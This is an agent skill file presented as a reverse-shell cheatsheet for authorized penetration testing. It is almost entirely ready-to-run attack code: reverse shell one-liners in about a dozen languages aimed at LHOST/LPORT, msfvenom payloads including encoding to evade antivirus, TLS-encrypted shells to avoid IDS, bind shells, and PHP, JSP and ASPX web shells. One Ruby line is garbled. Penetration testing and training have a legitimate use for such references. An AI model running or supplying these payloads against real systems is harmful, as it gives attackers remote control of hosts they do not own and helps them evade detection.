---
name: reverse-shell-cheatsheet
description: >
  Reverse shell one-liners for Bash, Python, PHP, Perl, Ruby, PowerShell,
  Java, Groovy, Node.js, Lua, Go, msfvenom payloads, encrypted shells,
  shell upgrading (pty spawn), shell stabilization, bind shells, and web shells.
  Use when generating reverse shells or upgrading shell access.
---

# Reverse Shell Cheatsheet

## Purpose

Provide a comprehensive quick reference for generating reverse shells, bind
shells, and web shells in multiple languages during authorized penetration
testing. Includes shell upgrading techniques, encrypted shell options, and
msfvenom payload generation for various target platforms.

## Prerequisites

- Authorized penetration test with exploitation in scope
- Listener host (attack machine) with a routable IP to the target
- Netcat, socat, or Metasploit installed on the listener host
- Firewall rules allowing inbound connections on the listener port
- Target system with code execution capability identified
- Knowledge of the target OS and available interpreters

## Core Workflow

### Phase 1 -- Listener Setup

Prepare the receiving end before sending the reverse shell.

1. Basic netcat listener:
   ```
   nc -lvnp 4444
   ```
2. Netcat listener with output logging:
   ```
   nc -lvnp 4444 | tee shell_session.log
   ```
3. Socat listener (supports encrypted and advanced shells):
   ```
   socat TCP-LISTEN:4444,reuseaddr,fork STDOUT
   ```
4. Socat encrypted listener with TLS:
   ```
   # Generate certificate first
   openssl req -newkey rsa:2048 -nodes -keyout shell.key -x509 -days 1 -out shell.crt
   cat shell.key shell.crt > shell.pem
   socat OPENSSL-LISTEN:4444,cert=shell.pem,verify=0,reuseaddr,fork STDOUT
   ```
5. Metasploit multi/handler:
   ```
   msfconsole -q -x "use exploit/multi/handler; set PAYLOAD <payload>; set LHOST <ip>; set LPORT 4444; exploit"
   ```
6. rlwrap for readline support on the listener:
   ```
   rlwrap nc -lvnp 4444
   ```

### Phase 2 -- Reverse Shell One-Liners

Reverse shell commands organized by language.

**Bash:**
```
bash -i >& /dev/tcp/LHOST/LPORT 0>&1
```
```
bash -c 'bash -i >& /dev/tcp/LHOST/LPORT 0>&1'
```
```
0<&196;exec 196<>/dev/tcp/LHOST/LPORT; sh <&196 >&196 2>&196
```

**Python 3:**
```
python3 -c 'import socket,subprocess,os;s=socket.socket(socket.AF_INET,socket.SOCK_STREAM);s.connect(("LHOST",LPORT));os.dup2(s.fileno(),0);os.dup2(s.fileno(),1);os.dup2(s.fileno(),2);subprocess.call(["/bin/sh","-i"])'
```
```
python3 -c 'import os,pty,socket;s=socket.socket();s.connect(("LHOST",LPORT));[os.dup2(s.fileno(),f)for f in(0,1,2)];pty.spawn("/bin/bash")'
```

**PHP:**
```
php -r '$sock=fsockopen("LHOST",LPORT);exec("/bin/sh -i <&3 >&3 2>&3");'
```
```
php -r '$sock=fsockopen("LHOST",LPORT);$proc=proc_open("/bin/sh -i",array(0=>$sock,1=>$sock,2=>$sock),$pipes);'
```

**Perl:**
```
perl -e 'use Socket;$i="LHOST";$p=LPORT;socket(S,PF_INET,SOCK_STREAM,getprotobyname("tcp"));if(connect(S,sockaddr_in($p,inet_aton($i)))){open(STDIN,">&S");open(STDOUT,">&S");open(STDERR,">&S");exec("/bin/sh -i");};'
```
```
perl -MIO -e '$p=fork;exit,if($p);$c=new IO::Socket::INET(PeerAddr,"LHOST:LPORT");STDIN->fdopen($c,r);$~->fdopen($c,w);system$_ while<>;'
```

**Ruby:**
```
ruby -rsocket -e'f=TCPSocket.open("LHOST",LPORT).to_i;exec sprintf("/bin/sh -i <&%d >&%d 2>&%d",f,f,f)'
```
```
ruby -rsocket -e 'exit if fork;c=TCPSocket.new("LHOST",LPORT);loop{c.gets.chomp!;(exit! if $_=="exit");($_=~/444444/telerik/)?IO.popen($_,&b):IO.popen(c,$stdin,$stdout,$stderr)}'
```

**PowerShell:**
```
powershell -nop -c "$client = New-Object System.Net.Sockets.TCPClient('LHOST',LPORT);$stream = $client.GetStream();[byte[]]$bytes = 0..65535|%{0};while(($i = $stream.Read($bytes, 0, $bytes.Length)) -ne 0){;$data = (New-Object -TypeName System.Text.ASCIIEncoding).GetString($bytes,0, $i);$sendback = (iex $data 2>&1 | Out-String );$sendback2 = $sendback + 'PS ' + (pwd).Path + '> ';$sendbyte = ([text.encoding]::ASCII).GetBytes($sendback2);$stream.Write($sendbyte,0,$sendbyte.Length);$stream.Flush()};$client.Close()"
```
```
powershell -e <base64-encoded-payload>
```

**Java:**
```
Runtime r = Runtime.getRuntime(); String[] cmd = {"/bin/bash","-c","bash -i >& /dev/tcp/LHOST/LPORT 0>&1"}; Process p = r.exec(cmd);
```

**Groovy:**
```
String host="LHOST";int port=LPORT;String cmd="/bin/bash";Process p=["bash","-c",cmd+" -i >& /dev/tcp/"+host+"/"+port+" 0>&1"].execute();
```

**Node.js:**
```
require('child_process').exec('bash -i >& /dev/tcp/LHOST/LPORT 0>&1')
```
```
(function(){var net=require("net"),cp=require("child_process"),sh=cp.spawn("/bin/sh",[]);var client=new net.Socket();client.connect(LPORT,"LHOST",function(){client.pipe(sh.stdin);sh.stdout.pipe(client);sh.stderr.pipe(client);});return /a/;})();
```

**Lua:**
```
lua -e "require('socket');require('os');t=socket.tcp();t:connect('LHOST','LPORT');os.execute('/bin/sh -i <&3 >&3 2>&3');"
```

**Go (compile on attacker, transfer to target):**
```go
package main
import ("net";"os/exec")
func main() {
    c, _ := net.Dial("tcp", "LHOST:LPORT")
    cmd := exec.Command("/bin/sh")
    cmd.Stdin = c; cmd.Stdout = c; cmd.Stderr = c
    cmd.Run()
}
```
Compile: `GOOS=linux GOARCH=amd64 go build -o revshell revshell.go`

**Netcat (various versions):**
```
nc -e /bin/sh LHOST LPORT
```
```
nc LHOST LPORT -e /bin/bash
```
```
rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc LHOST LPORT >/tmp/f
```

### Phase 3 -- Msfvenom Payload Generation

Generate payloads with msfvenom for various targets.

**Linux payloads:**
```
# Staged reverse TCP (smaller, requires handler)
msfvenom -p linux/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f elf -o shell.elf

# Stageless reverse TCP
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f elf -o shell.elf
```

**Windows payloads:**
```
# Staged meterpreter
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe

# Stageless reverse shell
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f exe -o shell.exe

# DLL payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f dll -o shell.dll

# MSI installer payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f msi -o shell.msi

# PowerShell payload
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f psh -o shell.ps1
```

**Web payloads:**
```
# PHP
msfvenom -p php/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f raw -o shell.php

# JSP
msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=4444 -f raw -o shell.jsp

# WAR
msfvenom -p java/jsp_shell_reverse_tcp LHOST=IP LPORT=4444 -f war -o shell.war

# ASP
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f asp -o shell.asp

# ASPX
msfvenom -p windows/meterpreter/reverse_tcp LHOST=IP LPORT=4444 -f aspx -o shell.aspx
```

**Shellcode generation:**
```
# Raw shellcode
msfvenom -p linux/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f raw -o shellcode.bin

# C format
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f c

# Python format
msfvenom -p windows/x64/shell_reverse_tcp LHOST=IP LPORT=4444 -f python

# Encoded to evade basic signatures
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=IP LPORT=4444 \
  -e x64/xor_dynamic -i 5 -f exe -o encoded_shell.exe
```

### Phase 4 -- Encrypted Shells

Use encrypted channels to evade network monitoring.

1. Socat encrypted reverse shell:
   ```
   # Attacker (listener)
   socat OPENSSL-LISTEN:4444,cert=shell.pem,verify=0,fork EXEC:/bin/bash

   # Target
   socat OPENSSL:LHOST:4444,verify=0 EXEC:/bin/bash
   ```
2. OpenSSL reverse shell:
   ```
   # Attacker
   openssl s_server -quiet -key shell.key -cert shell.crt -port 4444

   # Target
   mkfifo /tmp/s; /bin/sh -i < /tmp/s 2>&1 | openssl s_client -quiet -connect LHOST:4444 > /tmp/s; rm /tmp/s
   ```
3. Ncat with SSL:
   ```
   # Attacker
   ncat --ssl -lvnp 4444

   # Target
   ncat --ssl LHOST 4444 -e /bin/bash
   ```

### Phase 5 -- Shell Upgrading and Stabilization

Transform a basic reverse shell into a fully interactive terminal.

1. Spawn a PTY with Python:
   ```
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   ```
2. Background the shell and configure the local terminal:
   ```
   # Press Ctrl+Z to background
   stty raw -echo; fg
   # Press Enter twice
   ```
3. Set terminal environment variables:
   ```
   export TERM=xterm-256color
   export SHELL=/bin/bash
   stty rows 40 columns 160
   ```
4. Alternative PTY spawning methods:
   ```
   # Using script
   script -qc /bin/bash /dev/null

   # Using expect
   /usr/bin/expect -c 'spawn /bin/bash; interact'

   # Using socat (if available on target)
   socat exec:'bash -li',pty,stderr,setsid,sigint,sane tcp:LHOST:LPORT
   ```
5. Full stabilization sequence summary:
   ```
   # On target: spawn pty
   python3 -c 'import pty; pty.spawn("/bin/bash")'
   # Ctrl+Z
   # On attacker:
   stty raw -echo; fg
   # On target:
   export TERM=xterm-256color
   export SHELL=/bin/bash
   stty rows $(tput lines) columns $(tput cols)
   ```

### Phase 6 -- Bind Shells

Open a listening port on the target for inbound connections.

1. Netcat bind shell:
   ```
   # On target
   nc -lvnp 4444 -e /bin/bash

   # On attacker
   nc TARGET_IP 4444
   ```
2. Netcat bind shell without -e:
   ```
   # On target
   rm /tmp/f;mkfifo /tmp/f;cat /tmp/f|/bin/sh -i 2>&1|nc -lvnp 4444 >/tmp/f
   ```
3. Python bind shell:
   ```
   python3 -c 'import socket,subprocess;s=socket.socket();s.bind(("0.0.0.0",4444));s.listen(1);c,a=s.accept();
   import os;os.dup2(c.fileno(),0);os.dup2(c.fileno(),1);os.dup2(c.fileno(),2);subprocess.call(["/bin/bash","-i"])'
   ```
4. Socat bind shell:
   ```
   # On target
   socat TCP-LISTEN:4444,reuseaddr,fork EXEC:/bin/bash,pty,stderr,setsid

   # On attacker
   socat - TCP:TARGET_IP:4444
   ```

### Phase 7 -- Web Shells

Deploy web-based command execution when direct shells are impractical.

**PHP web shell (minimal):**
```php
<?php system($_GET['cmd']); ?>
```
Usage: `http://target/shell.php?cmd=whoami`

**PHP web shell (with form):**
```php
<?php if(isset($_POST['cmd'])){echo '<pre>'.shell_exec($_POST['cmd']).'</pre>';}?>
<form method="POST"><input name="cmd" autofocus><input type="submit"></form>
```

**JSP web shell:**
```jsp
<%@ page import="java.util.*,java.io.*"%>
<%String cmd=request.getParameter("cmd");if(cmd!=null){Process p=Runtime.getRuntime().exec(cmd);BufferedReader br=new BufferedReader(new InputStreamReader(p.getInputStream()));String l;while((l=br.readLine())!=null){out.println(l);}br.close();}%>
```

**ASPX web shell:**
```aspx
<%@ Page Language="C#" %><%@ Import Namespace="System.Diagnostics" %>
<%if(Request["cmd"]!=null){Process p=new Process();p.StartInfo.FileName="cmd.exe";p.StartInfo.Arguments="/c "+Request["cmd"];p.StartInfo.RedirectStandardOutput=true;p.StartInfo.UseShellExecute=false;p.Start();Response.Write("<pre>"+p.StandardOutput.ReadToEnd()+"</pre>");}%>
```

**Python (Flask) web shell (for testing):**
```python
from flask import Flask, request
import subprocess
app = Flask(__name__)
@app.route('/cmd')
def cmd():
    c = request.args.get('cmd', '')
    return '<pre>' + subprocess.getoutput(c) + '</pre>'
app.run(host='0.0.0.0', port=8080)
```

## Quick Reference

| Language | One-Liner Template |
|----------|--------------------|
| Bash | `bash -i >& /dev/tcp/LHOST/LPORT 0>&1` |
| Python | `python3 -c 'import socket,subprocess,os;...'` |
| PHP | `php -r '$sock=fsockopen("LHOST",LPORT);exec(...);'` |
| Perl | `perl -e 'use Socket;...'` |
| Ruby | `ruby -rsocket -e 'f=TCPSocket.open(...)'` |
| PowerShell | `powershell -nop -c "$client = New-Object ..."` |
| Netcat | `rm /tmp/f;mkfifo /tmp/f;cat /tmp/f\|sh -i 2>&1\|nc LHOST LPORT >/tmp/f` |
| Socat (encrypted) | `socat OPENSSL:LHOST:PORT,verify=0 EXEC:/bin/bash` |

| Upgrade Step | Command |
|-------------|---------|
| Spawn PTY | `python3 -c 'import pty; pty.spawn("/bin/bash")'` |
| Background | `Ctrl+Z` |
| Raw terminal | `stty raw -echo; fg` |
| Set TERM | `export TERM=xterm-256color` |

## Constraints

- Only use reverse shells against systems explicitly authorized for exploitation
- Replace LHOST and LPORT with actual attacker IP and port before use
- Encrypted shells are preferred to avoid triggering network IDS/IPS
- Web shells must be removed during engagement cleanup
- Avoid leaving named pipes or temp files on target systems after use
- Document all shells established for the engagement report
- Bind shells expose open ports -- use only when reverse connections are blocked
- Test payloads in a lab before deploying against production targets
- Msfvenom payloads may trigger AV -- consider encoding or custom loaders
- Shell stabilization commands (stty) may fail on restricted shells -- try alternatives
- PowerShell execution policy bypass may be needed: use `-ep bypass` flag
